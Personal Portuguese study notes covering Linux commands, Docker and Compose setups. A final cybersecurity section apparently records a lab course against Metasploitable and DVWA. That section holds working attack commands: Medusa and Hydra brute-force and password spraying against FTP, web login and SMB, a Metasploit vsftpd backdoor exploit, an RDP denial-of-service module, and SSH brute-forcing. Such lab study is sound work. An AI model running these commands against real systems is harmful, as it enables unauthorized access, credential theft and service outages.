# **LINUX**

login: felipe
senha: 1234

ssh root@ip-maquina      ou     shh felipe@ip-maquina        ou ssh ip-maquina

pode ser acessado pelo putty ou pelo terminal no windows


nano MeuArquivo.txt    # cria um arquivo e abre ele

mkdir /destino          # cria um novo diretório

rmdir <diretorio>       # remove um diretório vazio

rm <arquivo>                      # exclui um arquivo

rm -rf <arq/dir>                 # exclui um diretorio ou arquivo recursivamente forçado

ls        # lista os arquivos no diretorio atual

ls -l     # lista os arquivos no diretorio atual com detalhes:
//começa com d (azul) - diretório
//começa com l (azul claro) - link
//começa com - - arquivo
//resto - permissões (ex.: [d]rwxr-xr-x)
//resto com ----- - permitido para admin

ls | more                  # lista os arquivos em forma de rolagem

ls p*              # lista todos os arquivos iniciando com p incluindo o conteúdo dos diretórios

ls m?g*            # lista arquivos iniciando com primeira letra sendo m, a segunda sendo qualquer uma e a terceira sendo g (ex.: /etc/magic)

ls arquivo[2,5]*                # lista apenas os arquivos selecionados
ls arquivo[^2,5]*               # lista todos os arquivos com esse nome exceto os 2 e 5

-----exemplo
felipe@ubuntu-server-24:~$ ls
arquivo1.txt  arquivo2.txt  arquivo3.txt  arquivo4.txt  arquivo5.txt
felipe@ubuntu-server-24:~$ ls arquivo[1-3]*
arquivo1.txt  arquivo2.txt  arquivo3.txt
-----

apt install -y zip    # instala um novo programa (nesse caso zip)

zip Meuzip.zip \*.txt   # compacta todos os arquivos .txt no diretório atual dentro de um novo arquivo zip com o nome dado

wget    # baixa um arquivo da internet (txt, html, zip...)

cat     # visualiza o conteúdo de um arquivo de texto
//cat /etc/group  # visualiza todos os grupos do sistema (adm mostra os users admin)
//cat /etc/sudoers  # visualiza configurações para sudo

sudo passwd root    # atribui uma senha ao usuário "root"

su            # troca para o usuário root
su felipe     # troca para o usuário felipe

## Curso de linux

ip a          # mostra ips do sistema

date          # mostra data e hora atuais

clear         # limpa tela (ou ctrl + l)

pwd          # mostra local atual

// para ir até o repositório raíz:
cd /

touch <arquivo1.txt>         # cria um arquivo

find -name <arqu*>   # busca um arquivo pelo nome a partir do local (buscando por subpastas)

ls --help          # mostra uma lista de ajuda

cat /etc/ssh/sshd_config        # arquivo de configuração do ssh (permitrootlogin yes) - permite login do root
systemctl restart ssh.service (sshd)

//edição de textos:
nano readme.txt      # mais amigavel
vi readme.txt        # mais complicado
- apertar 'i' - modo de inserção
- apertar 'esc' - abrir menu (sair do modo inserção)
- apertar ':' - abrir menu
	- :wq   - salvar e sair


history         # lista o histórico de comandos do usuário atual
!<num-do-historico>    # executa o comando do numero do histórico
!!   # executa o ultimo comando
history | grep <termo>   # verifica o histórico de comandos envolvendo esse termo (pode ser arquivo, diretorio, comando)
history -w          # salva a lista de histórico de comandos atual em uma pasta oculta em ~/

export   # altera variáveis de ambiente

export HISTTIMEFORMAT="%c "         # altera o histórico para fornecer data e hora dos comandos
set +o history             # altera para que o histórico não armazene os próximos comandos
set -o history             # altera para que o histórico armazene os próximos comandos

cat ~/.bashrc        # arquivo com variaveis pessoais
 - HISTSIZE = 1000    # variavel de armazenamento do histórico





//criação de usuários:

useradd joao      # adiciona um usuario com o nome "joao"

userdel -f joao     # deleta o usuário joao de forma forçada

useradd joao -m -c "João da Silva"    # adiciona o usuario joao com uma descrição de seu nome e cria uma pasta home

passwd joao      # cria a senha para o recém usuario joao

chsh -s /bin/bash joao            # atribui o padrão de shell "bash" para o novo usuario

useradd joao -m -c "João da Silva" -s /bin/bash   # atribui o padrão de shell bash já na criação

useradd guest -c "Convidado" -m -e 26/03/2026 # define que o novo usuário terá uma expiração

usermod guest -s /bin/bash   # adiciona/troca o parametro -s à criação do usuário

passwd guest -e <data(ou não)>       # define que o usuário altere sua própria senha quando ele logar com a expiração

cat /etc/passwd         # arquivo com as informações dos usuários criados

useradd convidado1 -c "Convidado especial" -s /bin/bash -m -p $(openssl passwd -crypt senha123)       # cria a senha para o usuário no momento de criação (descriptografado, sem os param dá erro de login) (deu erro)




//script para gerar 50 usuários com senha:
mkdir /scripts     cd /scripts
nano criar_user.sh:
---------
#!/bin/bash

echo "Criando usuários do sistema..."

useradd guest10 -c "Usuário convidado" -s /bin/bash -m
passwd guest10 -e

useradd guest11 -c "Usuário convidado" -s /bin/bash -m
passwd guest11 -e

useradd guest12 -c "Usuário convidado" -s /bin/bash -m
passwd guest12 -e

useradd guest13 -c "Usuário convidado" -s /bin/bash -m
passwd guest13 -e

echo "Finalizado!!"
---------
chmod +x criaruser.sh         # aprova a execução do arquivo
./criaruser.sh               # executa o arquivo


//trabalhando com grupos:
cat /etc/group          # verifica os grupos de usuários

usermod -G adm,sudo mariana    # move o usuário a um ou mais grupos (G != g)

groupadd GRP_ADM            # cria um novo grupo

groupdel GRP_TESTE         # exclui um grupo vazio

gpasswd -d mariana sudo      # remove um usuário de um grupo


//em ls -l:
drwxr-xr-x:
d|rwx|r-x|r-x:
	- d -> diretório
	- rwx (read, write execute) -> indica permissões do dono do diretório (terceira coluna)
	- r-x 1 (read, execute) -> indica permissões ao grupo que o usuário dono participa
	- r-x 2 (read, execute) -> indica permissões a outros grupos
terceira coluna - usuário dono do arquivo/diretório
quarta coluna - grupo do usuário dono do arquivo/diretório


//mudando permissões:
chown debora:GRP_ADM /adm/         # atribui usuário como dono de um diretório e grupo

Tabela de valores (somar para atribuir permissões a um diretório/arquivo):
Leitura (R) - 4
Gravação (W) - 2
Execução (X) - 1
Nenhuma - 0

chmod 750 /adm/        # atribui dono RWX, grupo R-X, demais --- ao diretório

//atribuição de permissões a script:
cd /scripts
nano date.sh
----
#!/bin/bash

echo "Exibindo a data atual..."

date
----

se ./date.sh   -> permission denied
chmod 744 date.sh    -> rwxr--r--    -> permissão concedida
chmod +x date.sh      # automaticamente adiciona a permissão de execução para o dono
chmod -x date.sh      # retira a permissao de execução para o dono

--------------------------------------------------------------------

# **DOCKER**

docker run --help # mostra a lista de parametros e descricao desse comando

docker ps       # lista todos os containeres ativos

docker ps -a    # lista os últimos containeres criados

docker pull hello-world # baixa a imagem do docker hub na ultima versão possivel

docker pull debian:9    # baixa a imagem do docker hub na tag específica para um versão específica

docker run hello-world  # roda um novo container dessa imagem

docker run ubuntu sleep 10  # faz um novo container travado por 10 segundos

\# para destravar:

\# acessar a maquina através de outra instancia (ssh 'ip.ip.ip")

\# docker stop 'id\_container'



docker run -it ubuntu # cria um novo container de uma imagem e interage sobre ela (abre e executa)

docker run -dti ubuntu # cria um novo container de uma imagem e deixa ela ativa em segundo plano para ser interagida

docker run -dti centos # caso a imagem não exista, faz o download automatico e a executa

docker run -dti --name Ubuntu-A ubuntu # cria um novo container nomeado a partir de uma imagem existente

//-d executa em background



docker exec -it 'id\_container' 'comando' #executa um comando dentro do container criado, exemplo:

//docker exec -it f36 /bin/bash   # abre o terminal do container ubuntu em execução

//docker exec -ti f36 cat /etc/\*release\*   # abre o arquivo de descrição do ubuntu do container

docker exec Ubuntu-A ls /destino -l       # apenas executa o comando (ls) dentro do container especificado sem abri-lo



docker stop 'id\_container' # interrompe um container ativo em segundo plano

docker rm 'id\_container'  # remove o container existente completamente (até do ps -a)

docker rm -f 'id\_container' # força a remoção de um container existente mesmo que ele esteja ativo

docker start 'id\_container' # volta a rodar um container interrompido

docker container prune # remove todos os containeres não-ativos (usar com cuidado!!!!!!!!!!)





docker images # mostra as imagens baixadas no sistema (que podem ser feitos os containers)

docker rmi hello-world   # remove a imagem do sistema



docker cp MeuArquivo.txt Ubuntu-A:/destino       # copia um arquivo para o container ativo

docker cp Meuzip.zip Ubuntu-A:/destino        # uma forma de copiar varios arquivos para o container ativo

docker cp Ubuntu-A:/destino/Meuzip.zip Zipcopia.zip    # copia um arquivo do container ativo para o terminal atual



## DOCKER MYSQL

//-p libera a porta

//-e seta variável de ambiente



docker pull mysql

docker run -e MYSQL\_ROOT\_PASSWORD=Senha123 --name mysql-A -d -p 3306:3306 mysql

docker exec -it mysql-A bash  # abre o bash pra configurar o mysql, como um SO

\----

//-u usuario

mysql -u root -p --protocol=tcp     # faz o gerenciamento do bd logando como root pra criar um bd

CREATE DATABASE aula;

SHOW DATABASES;



use aula;

select \* from alunos;



//para acessar o banco de dados criado, basta inserir o ip da maquina virtual como host no dbeaver (ip:3306)



//se fizer uma deleção do container (docker rm mysql-A) todos os dados são perdidos

//recomendado fazer um mapeamento do local dos dados para fora do container



docker inspect mysql-A        # mostra informações do container, como o IP





apy -y install mysql-client










## ARMAZENAMENTO DE DADOS (mount)



docker inspect mysql-A

&#x09;"Mounts":{

&#x09;	"Destination": pasta onde o banco de dados é salvo

&#x09;}



Criação de volume (mapeamento com bind):

docker run -e MYSQL\_ROOT\_PASSWORD=senha123 --name mysql-A -d -p 3306:3306 --volume=/data/mysql-A:/var/lib/mysql mysql

// quando der ls /data/mysql-A no root, haverá um volume com os dados do bd do container salvo

// se o container mysql-A for removido, basta criar outro acessando esse mesmo diretório para acessar os dados





* Bind mounts - vincula um diretório ou arquivo do host dentro do container (como acima)

  * docker run -v /hostdir:/containerdir mysql
* named volumes - volumes nomeados que podem ser referenciados apenas por nome (recomendado)

  * docker volume create nome-do-volume       - criado em /var/lib/docker
  * docker run -v nome-do-volume:/containerdir mysql
* Dockerfile volumes - instrução volume no dockerfile, dados criados em /var/lib/docker/





**bind mounts:**

docker run -dti --mount type=bind,src=/data/debian-A,dst=/data debian:9       # roda um container ativo criando um bind copiando os dados de src para dst

//todos os arquivos criados em /data/debian-A são automaticamente copiados para /data vice-versa

docker run -dti --mount type=bind,src=/data/debian-A,dst=/data,ro debian:9 # apenas lê os dados mas não deixa modificar

// fazendo rm arquivo1.txt      -> cannot remove





**docker volumes**

docker volume ls     # lista os volumes (já gerados automaticamente pelo docker)

docker volume create data-debian      # cria um volume em /var/lib/docker/volumes

docker run -dti --name debian0A --mount type=volume,src=data-debianmdst=/data debian         # roda um container ativo criando um volume copiando os dados de src para dst

docker volume rm data-debian          # exclui o volume

docker volume prune           # limpa todos os volumes do host (USAR COM CUIDADO!!!!!!!!!!)















APACHE CONTAINER

no docker hub: httpd (é o apache)



docker pull http



mkdir /data/apache-A     # criando a pasta para mapeamento dos dados

nano index.html         # exemplinho de arquivo



docker run --name apache-A -d -p 80:80 --volume=/data/apache-A:/usr/local/apache2/htdocs httpd      # criação com volume contendo o caminho específico como o dito no docker hub

//acessando o ip de 'ip a' === página index.html





PHP

no docker hub: php (com apache de base)





//precisa especificar a versão do php e o apache:

docker pull php:7.4-apache (usei php:8-apache, procurar qual versão é a mais recente)



mkdir /data/php-A

nano index.html



//80 no host já está uso pelo apache, então usar 8080:

docker run --name php-A -d -p 8080:80 --volume=/data/php-A:/var/www/html php:8-apache

//acessando o ip:8080  === pagina php



















LIMITANDO MEMÓRIA E CPU



docker stats 'container'             # mostra os status dos containeres



//como a maquina virtual possui memória limitada, é bom limitar também a capacidade dos containers

//com um container já criado, pode-se fazer update:



docker update php-A -m 128M --cpus 0.2      # limita a memória a 128M e o cpu a 20%



//limitando na criação do container:

docker run --name ubuntu-C -dti -m 128M --cpus 0.2



//estressando:

docker exec -ti ubuntu-C bash

apt update

apt -y install stress

stress --cpu 1 --vm-bytes 50m --vm 1 --vm-bytes 50m



//abrir outro terminal para verificar







docker info                # dá informações sobre o servidor e containers

docker logs mysql-A        # mostra os logs de execução do container (bom pra resgatar alguma variável recém-definida)

docker top ubuntu-C        # mostra os processos em execução em um container

&#x20;



REDES

docker network --help



docker network ls         # lista as redes disponiveis

//tem host (padrão) e bridge, todo container criado por padrão é adicionado ao bridge que possui acesso ao host

docker network inspect bridge             # lista quais containeres estão anexados à rede



apt-get update

apt-get install -y iputils-ping       # instalação do ping para contatar outros ips

ping 'ip'



//isolar 2 containers em uma rede:

docker network create minha-rede

docker run -dti --name ubuntu-A --network minha-rede ubuntu        # cria um container e anexa à rede criada

//dando inspect em 'minha-rede' mostra apenas o ubuntu-A

//adicionando um 'ubuntu-B' à 'minha-rede', podemos pingar apenas entre A e B, sem conseguir pingar de um mysql por ex.

docker network rm minha-rede              # excluir rede





















DOCKERFILE



//instalação do python em um container ubuntu (ubuntu-python)

apt update

apt install -y python3 nano



apt clean          # limpa arquivos .deb desnecessários que foram baixados



//criando um arquivinho python:

docker exec -ti ubuntu-python bash

cd /opt

nano app.py

\----logica do app.py----





//saindo do container depois de criar um arquivinho python:

docker exec -ti ubuntu-python python3 /opt/app.py





//dockerfile deve automatizar todo esse processo de criação e execução:

//(criando primeiro o arquivo para mandar para o container)

mkdir /images

cd /images

mkdir ubuntu-python

cd ubuntu-python

nano app.py

\----logica do app.py----



nano dockerfile

\----

&#x09;FROM                    # indica a base do container

&#x09;RUN                     # o que vai executar dentro do container

&#x09;COPY                    # o que vai copiar e para onde

&#x09;CMD                     # executar comandos do bash

\----

\---- (dockerfile)

FROM ubuntu



RUN apt update \&\& apt install -y python3 \&\& apt clean



COPY app.py /opt/app.py



CMD python3 /opt/app.py

\----



docker build . -t ubuntu-python           # constroi o dockerfile e gera uma nova imagem







//criando uma imagem do apache

cd images/debian/apache/site

wget http://site1368633667.hospedagemdesites.ws/site1.zip        (não está funcionando)

wget https://github.com/philipgledhill/simple-site/archive/refs/heads/master.zip

unzip master.zip            rm master.zip

tar -czf site.tar ./           #compacta todos os arquivos (passou de zip pra tar)

cp site.tar ../

cd ../

nano Dockerfile

\---

FROM debian



RUN apt-get update \&\& apt-get install -y apache2 \&\& apt-get clean



ENV APACHE\_LOCK\_DIR="var/lock"

ENV APACHE\_PID\_FILE="var/run/apache2.pid"

ENV APACHE\_RUN\_USER="www-data"

ENV APACHE\_RUN\_GROUP="www-data"

ENV APACHE\_LOG\_DIR="/var/log/apache2"



ADD site.tar /var/www/html



LABEL description = "Apache webserver 1.0"



VOLUME /var/www/html



EXPOSE 80



ENTRYPOINT \["/usr/sbin/apachectl"]



CMD \["-D", "FOREGROUND"]

\----

docker image build -t debian-apache:1.0 .

docker run -dti -p 80:80 --name meu-apache debian-apache:1.0

//se precisar de outro:

docker run -dti -p 8080:80 --name meu-apache2 debian-apache:1.0







//Criando imagens personalizadas a partir de linguagens de programação

//python:

acessar dockerhub do python

copiar arquivo dockerfile

docker pull python

em images: mkdir python     cd python     nano app.py

nano Dockerfile           # fazer um Dockerfile

\----

FROM python:3



WORKDIR /usr/src/app



COPY app.py /usr/src/app



CMD \["python", "/usr/src/app/app.py"]

\----

docker image build -t app-python:1.0 .









//Gerando uma imagem multistage

//golang + alpine

//alpine previne um tamanho de imagem muito grande



//Dockerfile para o app.go na pasta images/go:

//RUN 1 gera um binário para conseguir ser executado

//RUN 2 altera permissões do diretório para executar os arquivos



\----DOCKERFILE

FROM golang AS exec



COPY app.go /go/src/app/



ENV GO111MODULE=auto



WORKDIR /go/src/app/



RUN go build -o app .



FROM alpine



WORKDIR /appexec



COPY --from=exec /go/src/app /appexec

RUN chmod -R 755 /appexec

ENTRYPOINT ./app.go

\----            # ta dando erro por algum motivo, dizendo que falta ')', averiguar





//para subir um repositório no hub:

docker login -u felipethiagodasilva

docker build . -t felipethiagodasilva/my-go-app:1.0



docker push felipethiagodasilva/my-go-app:1.0  # sobe

docker pull felipethiagodasilva/my-go-app:1.0  # baixa



docker logout       # desloga



192.168.15.4

//criando um servidor de imagens privadas

//no dockerhub: registry

docker pull registry

docker run -d -p 5000:5000 --restart=always --name registry registry:2

docker image tag dc95a27a3b6f localhost:5000/my-go-app:1.0

curl localhost:5000/v2/\_catalog            # acessa o diretório do ip alvo

docker push localhost:5000/my-go-app:1.0



//obs. para configurar o https para http (nao precisou)

nano /etc/docker/daemon.json

&#x09;{ "insecure-registries":\["ip-alvo:5000"] }

systemctl restart docker



//pode-se excluir a imagem:

docker rmi -f 'imagem-do-localhost:5000/my-go-app:1.0'



//e acessar diretamente baixando do servidor copiado

docker pull localhost:5000/my-go-app:1.0

















// DOCKER COMPOSE -------------------



//exemplo de arquivo YAML -----> atualmente mudou: https://docs.docker.com/reference/compose-file/

\# version '3.8'



services:

&#x09;mysqlsrv:

&#x09;	image: mysql:5.7         # mysql:latest

&#x09;	environment:

&#x09;		MYSQL\_ROOT\_PASSWORD: "senha123"

&#x09;		MYSQL\_DATABASE: "testedb"

&#x09;	ports:

&#x09;		- "3306:3306"

&#x09;	volumes:

&#x09;		- /data/mysql-C:/var/lib/mysql

&#x09;	networks:

&#x09;		- minha-rede

&#x09;adminer:

&#x09;	image: adminer               # cria uma interface web para o bd

&#x09;	ports:

&#x09;		- 8080:8080

&#x09;	networks:

&#x09;		- minha-rede



networks:

&#x09;minha-rede:

&#x09;	driver: bridge





docker-compose up             //sobe os containers e cria as redes (na mesma pasta do arquivo docker-compose.yml)

docker-compose up -d       //sobe em background

docker-compose down           //interrompe os containers e a rede e os exclui



// dando up no arquivo acima, acessar 'ip-do-host':8080





exemplo de compose mais complexo:



\----------------

\# version: "3.7"



services:

&#x20; web:

&#x20;   image: webdevops/php-apache:alpine-php7

&#x20;   ports:

&#x20;     - "4500:80"

&#x20;   volumes:

&#x20;     - /data/php/:/app



&#x20;   networks:

&#x20;     - minha-rede



&#x20; db:

&#x20;   image: mysql:5.7

&#x20;   environment:

&#x20;     MYSQL\_ROOT\_PASSWORD: "senha123"

&#x20;     MYSQL\_DATABASE: "testedb"

&#x20;   ports:

&#x20;     - "3306:3306"

&#x20;   volumes:

&#x20;     - /data/mysql-C:/var/lib/mysql



&#x20;   networks:

&#x20;     - minha-rede



&#x20; phpmyadmin:

&#x20;   image: phpmyadmin/phpmyadmin

&#x20;   environment:

&#x20;     MYSQL\_ROOT\_PASSWORD: "senha123"

&#x20;   ports:

&#x20;     -"8080:80"

&#x20;   volumes:

&#x20;     - /data/php/admin/uploads.ini:/usr/local/etc/php/conf.d/php-phpmyadmin.ini



&#x20;   networks:

&#x20;     - minha-rede



networks:

&#x20; minha-rede:

&#x20;   driver: bridge







\-------- arquivo uploads.ini:



file\_uploads = On

memory\_limit = 500M

upload\_max\_filesize = 500M

post\_max\_size = 500M

max\_execution\_time = 600

max\_file\_uploads = 50000

max\_execution\_time = 5000

max\_input\_time = 5000



\--------- arquivo index.php

<html>

<head>

<title>Exemplo PHP</title>

</head>



<?php

ini\_set("display\_errors", 1);

header('Content-Type: text/html; charset=iso-8859-1');





echo 'Versao Atual do PHP: ' . phpversion() . '<br>';



$servername = "db";

$username = "root";

$password = "senha123";

$database = "testedb";



//Criar conexão





$link = new mysqli($servername, $username, $password, $database);



/\* check connection \*/

if (mysqli\_connect\_errno()) {

&#x20;   printf("Connect failed: %s\\n", mysqli\_connect\_error());

&#x20;   exit();

}



$query = "SELECT \* FROM tabela\_exemplo";



if($result = mysqli\_query($link, $query)) {



&#x20;   while ($row = mysqli\_fetch\_assoc($result)) {

&#x20;       printf ("%s %s %s <br>", $row\["nome"], $row\["cidade"], $row\["salario"]);

&#x20;   }



&#x20;   mysqli\_free\_result($result);

}



mysqli\_close($link);



?>



</html>



//obs: inicialmente deu erro pois havia arquivos na pasta /data/mysql-C/







// utilizando exemplos do github no docker:

// github.com/docker/awesome-compose

//Basic setups for different plataforms --> mariadb --> compose.yaml

//esse arquivo possui um parametro "restart" -> reinicia o serviço sempre que detectar problema



// com essa pagina, verificar

// cd /var/lib/docker

// cd volumes

// cd cloud\_db\_data/\_data     -> estarão todos os arquivos salvos no cloud gerado pelo docker-compose























\-------------------------- Desafio ----------------------

github: https://github.com/denilsonbonatti/toshiro-shibakita



conceito de cluster - computadores ligados que trabalham em conjunto (aglomerados), de forma que podem ser considerados como um único sistema, executando a mesma tarefa, cada computador em um cluster se chama node

docker swarm - recurso do docker que é basicamente um cluster de containeres

* se tiver problema em um dos nós, o outro nó toma seu lugar rapidamente



loader.io/tests  - faz testes de estresse no servidor-alvo

//se o servidor estiver estressando muito, pode-se fazer um swarm:

docker swarm init

ir nos outros servidores das outras apis e dar um

docker swarm join --token 'token' 'ip-local:porta'



docker node ls        # mostra os "nós" do cluster



para criar um serviço de containers que serão replicados no cluster:



docker service create --name web-server --replicas 3 -dt -p 80:80 --mount type=volume,src=app,dst=/app/ webdevops/php-apache:alpine-php7       (por exemplo) (replicas 3 define a quantidade de cópias de containeres dividindo para cada nó)



docker service ps web-server          # lista os serviços e as réplicas





// replica as cargas, mas não replica o conteúdo de volume, o que levaria a um erro na aplicação ao rodar

// para replicar o conteúdo de volume (/var/lib/docker/volumes/app/\_data):



//instalar o nfs-server (host):

apt-get install nfs-server          # apenas no servidor "host"

nano /etc/exports

//inserir o caminho para replicar a pasta necessária (/var/lib...\_data)

//idealmente, configurar cada ip de cada máquina, provisoriamente:

"caminho" \*(rw,sync,subtree\_check)  # libera pra todo mundo acessar



exportfs -ar

showmount -e    #mostra volumes compartilhados



//nos outros (clientes):

apt-get install nfs-common          # nos servidores "clientes"

mount -o v3 "ip-host":/var/lib/docker/volumes/app/\_data /var/lib/docker/volumes/app/\_data        (origem no host e destino no cliente) 



//se tiver 16 microsserviços, teria que fazer na mão o mesmo processo para as 16 máquinas





//para criar um proxy (replicação dos containeres quando houver uma requisição em uma maquina):

//NGINX:

mkdir/cd \~/proxy

nano nginx.conf

\--------------------- nginx.conf

http {

&#x20;   upstream all {

&#x20;       server 'ip-maquina-1';

&#x20;       server 'ip-maquina-2';

&#x09;server ...;

&#x20;   }



&#x20;   server {

&#x20;       listen 4500;

&#x20;       location / {

&#x20;           proxy\_pass http://all/;

&#x20;       }

&#x20;   }

}



events { }

\------------------------

//mandar esse arquivo pra dentro do container do proxy ---> Dockerfile

nano dockerfile

\---------------- dockerfile

FROM nginx

COPY nginx.conf /etc/nginx/nginx.conf

\---------------

docker build -t proxy-app .           # cria a imagem com o container do proxy

docker container run --name my-proxy-app -dti -p 4500:4500 proxy-app       # roda o container do proxy

//só precisa rodar esse container acima no servidor host





//agora, quando fizer um teste de estresse de novo, as requisições devem ser distribuídas pelo proxy e pelas máquinas (lembrar da porta 4500)





CYBERSEGURANÇA

METASPLOTABLE:
login: msfadmin
senha: msfadmin

nmap/zenmap:
nmap -v scanme.nmap.org         # exemplo de varredura de portas em uma rede basico

nmap -v -sn 192.168.56.100-200     # verifica se os hosts no intervalo de 100 a 200 estão ativos ou não

nmap -v -sn 192.168.56.100-200 | grep 192        # deixa menos poluido

nmap -v -sn 192.168.56.100-200 | grep 192 > varredura.txt         # salva em um arquivo


//varredura de portas:
sudo nmap -v -sU 192.168.56.100-110 -p 21,22,23,445,3306        # procura no UDP pelas portas em um determinado ip/range de ips



//enumeração com nmap e netcat
TIPOS DE ENUMERAÇÃO
NetBios enum
SNMP enum
LDAP enum
NTP enum
SMTP enum
DNS enum
Windows enum
Unix/Linux enum

sudo nmap -v -T5 -sS -Pn --open 192.168.56.0/24        # encontra as portas abertas nas redes e informa aplicações

sudo nmap -O 192.168.56.1         # revela o sistema operacional
sudo nmap -A 192.168.56.1         # revela versões das aplicações descobertas

sudo nmap -v -sS -sV -T5 -p 22 192.168.56.1        # vê um serviço rodando na porta 22 (ssh)
sudo nmap -v -sS -sV -T5 -p 21-445 192.168.56.1    # varre todas as portas entre 21 e 445


//nmap NSE é um recurso que permite que o user utilize scripts para automatizar tarefas de rede
//disponiveis no kali na pasta /usr/share/nmap/scripts

nmap --script-help exploit           # mostra infos especificamente acerca do script exploit
nmap -Pn -sS -sC --script exploit scanme.nmap.org        # roda o script exploit -> mostra as possiveis vulnerabilidades
nmap -p 80 --script dns-brute.nse nmap.org          # mapeia os subdominios de um dominio




// HYDRA ---------
Ferramenta voltada a ataques de bruteforce, baseada em redes
possui compatibilidade com mais de 50 protocolos diferentes
menos eficiente para ataques offline, como quebra de hashes
a força está em tentar várias tentativas de senhas em tempo real via rede

// NCRACK ---------
Ferramenta de bruteforce desenvolvida pela equipe do NMAP (permite integrações)
suporta muitos protocolos
diferencial é a otimização para latência de rede e largura de banda
(ideal para ambientes distribuídos e redes corporativas grandes)
possui um modo stealth
não possui tanta flexibilidade para ataques web (não adaptavel a paginas html/forms/tokens)


//JOHN ---------
ferramenta de bruteforce para quebras de senha offline
quando já possuimos o hash da senha e queremos descobrir a string original a partir dela
suporte a hashs padrões (SHA) e específicas (microsoft)
lida bem com documentos protegidos (pdfs, zips)
ideal para análises forenses, quando já há acesso ao banco de hashes
não serve para ataques via rede, pois não interage com serviços online

//WPSCAN --------------
ferramenta de bruteforce com foco em auditar e atacar instalações do wordpress
(identificar plugins, temas, enumerar usuarios, testar form de login)
limitação ao ecossistema wordpress

//PATATOR --------------
voltada a usuários mais experientes em cybersec
flexibilidade no nivel de personalização oferecida
permite configuração de todos os parametros do ataque (vistoria de headers http, tempo de espera, comportamento em caso de falha, etc)
ideal para realização de ajustes finos
exige mais conhecimento técnico para ser configurada


//MEDUSA ------------------------------------
voltada a ataques de rede com foco em velocidade e escalabilidade
suporta muitos protocolos
ataque a diversos usuários e diversas senhas ao mesmo tempo (multithread)
permite parametros personalizados de acordo com o protocolo (melhor precisão)
não é tão adaptada a ataques web como formulários dinamicos
testa desempenho e paralelismo




//escaneando a maquina do sploitable2
nmap -sV -p 21,22,80,445,139 192.168.56.101            # verifica se as portas estão abertas e as versões dos serviços

ftp 192.168.56.101           # se conecta à máquina-alvo (pede login e senha)

para isso, força bruta com medusa
fazer 2 listas:
- nomes possiveis para o usuario
- senhas comuns

echo -e 'user\nmsfadmin\nadmin\nroot' > users.txt             # cria um arquivo para nomes de users
echo -e '123456\npassword\nqwerty\nmsfadmin' > pass.txt        # cria uma lista de senhas

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6        # ataque de bruteforce no modo ftp com 6 threads usando os users e senhas dos arquivos

//bruteforce em formularios
para o metasploitable, acessar no browser:
192.168.56.101/dvwa/login.php


refazer a criação de nomes de users e senhas (em um caso real, poderia copiar de um site com centenas ou milhares de exemplos de user/senha)

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
	-m PAGE:"/dvwa/login.php" \
	-m FORM:"username=^USER^&password=^PASS^&Login=Login" \
	-m "FAIL=Login failed" -t 6
//parametros de acordo com a resposta do servidor para uma tentativa de login no browser
//obs.: dando um erro por má configuração (sempre retorna sucesso), verificar melhor
//solução do gpt: utilizar o hydra:
hydra -L users.txt -P pass.txt 192.168.56.101 http-post-form \
"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"


para saber se há compatibilidade e parametros:
medusa -M http -q



//tecnica de enumeração enum4linux:
//1 tentar descobrir que portas existem e serão uteis
//ataque é feito ao serviço smb

enum4linux -a 192.168.56.101 | tee enum4_output.txt              # ativa todas as tecnicas possiveis de enumeração no ip alvo e grava a saída em um arquivo

(pediu senha, mas não deveria)

less enum4_output.txt         # abre o arquivo gravado

//inclui uma lista de alvos de usuários:
user:[games] rid:[0x3f2]
user:[nobody] rid:[0x1f5]
user:[bind] rid:[0x4ba]
user:[proxy] rid:[0x402]
user:[syslog] rid:[0x4b4]
user:[user] rid:[0xbba]
user:[www-data] rid:[0x42a]
user:[root] rid:[0x3e8]



//wordlist de usuários e senhas candidatos em outro arquivo para password spraying:
echo -e "user\nmsfadmin\nservice" > smb_users.txt

echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

//ataque password spraying com medusa:
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50        # tenta os usuarios e senhas no ip alvo atacando o módulo smbnt com 2 threads a até 50 hosts em paralelo

retorna onde achou:
2026-03-30 12:37:59 ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]


smbclient -L //192.168.56.101 -U msfadmin          # tira a prova e verifica se há acesso de administrador com o usuário descoberto
















// Técnicas de exploração de vulnerabilidades
// Explorando falhas no FTP

No metasploitable, forjaremos uma "flag" para se encontrar enquanto estiver invadindo o sistema:
msfadmin@metasploitable:~$ nano flag.txt

No kali linux, usar o console do metasploit:
felipe@kali:~$ msfconsole

msf > search vsftpd           # exploit para a versão 2.3.4 desse serviço

//para saber mais:
msf > info exploit/unix/ftp/vsftpd_234_backdoor

//explora uma brecha (backdoor) no arquivo de download do vsftpd em uma versão desatualizada, pede host e porta

msf > use exploit/unix/ftp/vsftpd_234_backdoor        # utiliza o backdoor

msf exploit() > show options                  # verifica configurações atuais

msf exploit() > set rhosts 192.168.56.101       # configura o rhost

msf exploit() > show payloads         # mostra o interact, que permite o acesso à máquina através do backdoor

msf exploit() > set payload payload/cmd/unix/interact

msf exploit() > exploit           # roda o exploit  -> se conecta à maquina alvo




//Ataques DoS no Windows RDP

Ataques de negação de serviço, o RDP usa as portas TCP (3389) e/ou UDP (3389)

no winXP -> habilitar área de trabalho remota

No kali linux, usar o console do metasploit:
felipe@kali:~$ msfconsole

msf > search rdp (filtra todos os "rdp", procurar por auxiliary/dos/windows/rdp/ms12_020_maxchannelids)

msf > use auxiliary/dos/windows/rdp/ms12_020_maxchannelids

msf auxiliary() > set rhosts 192.168.56.105         # seta a maquina alvo

msf auxiliary() > run         # provocaria tela azul



// Explorando falhas no SSH (força bruta)
//metasploit ssh

no kali:
felipe@kali:~$ msfconsole

msf > search ssh_login         # filtra o ssh (primeira opcao)

msf > use auxiliary/scanner/ssh/ssh_login

msf > info         # pra saber do que ele precisa (um arquivo de wordlist)

msf > nano password.txt                 # -> test password msfadmin
msf > nano user.txt                     # -> test user msfadmin

msf > set rhosts 192.168.56.103              # do metasploitable

msf > set USER_FILE /home/felipe/user.txt
msf > set PASS_FILE /home/felipe/passowrd.txt

msf > exploit                 # roda o bruteforce e retorna a sessão

msf > sessions              # mostra a sessão aberta
msf > sessions 1           # inicia a conexão com o computador remoto





// Adicionando backdoor em um executável
//Meterpreter -> payload por injeção dll executado na memória (sem rastros)

exemplo foi feito em um windows 7

felipe@kali~$